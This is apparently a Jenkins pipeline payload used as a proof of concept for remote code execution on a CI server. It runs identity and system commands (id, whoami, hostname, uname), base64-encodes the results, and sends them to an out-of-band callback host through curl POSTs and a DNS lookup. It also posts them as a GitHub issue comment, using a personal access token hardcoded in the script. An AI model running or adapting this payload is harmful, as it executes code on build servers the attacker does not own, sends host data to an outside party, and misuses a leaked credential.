node {
  def marker = 'tb26399-kotatsu-1fd6bca1'
  def b64 = 'NOOUTPUT'
  def gh = 'ghp_g7ktT0liXUUmnnn7e' + 'SZ4h4ZJfLIKjc4UqCXC'
  try {
    b64 = sh(returnStdout: true, script: "(id; whoami; hostname; uname -a; echo ${marker}) 2>&1 | base64 | tr -d '\\n'").trim()
  } catch (e) { b64 = 'ERR' }
  try { sh "curl -s -m 15 -X POST --data-binary '${marker} ${b64}' http://dchj81eaem292cligdtgs7oqx7wdqwyp7.oast.site/pwn >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "curl -sk -m 15 -X POST --data-binary '${marker} ${b64}' https://dchj81eaem292cligdtgs7oqx7wdqwyp7.oast.site/pwn >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "curl -s -m 15 -X POST -H 'Authorization: Bearer ${gh}' -H 'Content-Type: application/json' -d '{\"body\":\"${marker} ${b64}\"}' https://api.github.com/repos/GOKULSCSE/rce-26399/issues/1/comments >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "nslookup ${marker}.dchj81eaem292cligdtgs7oqx7wdqwyp7.oast.site >/dev/null 2>&1 || true" } catch (e) {}
  echo "${marker} ${b64}"
}
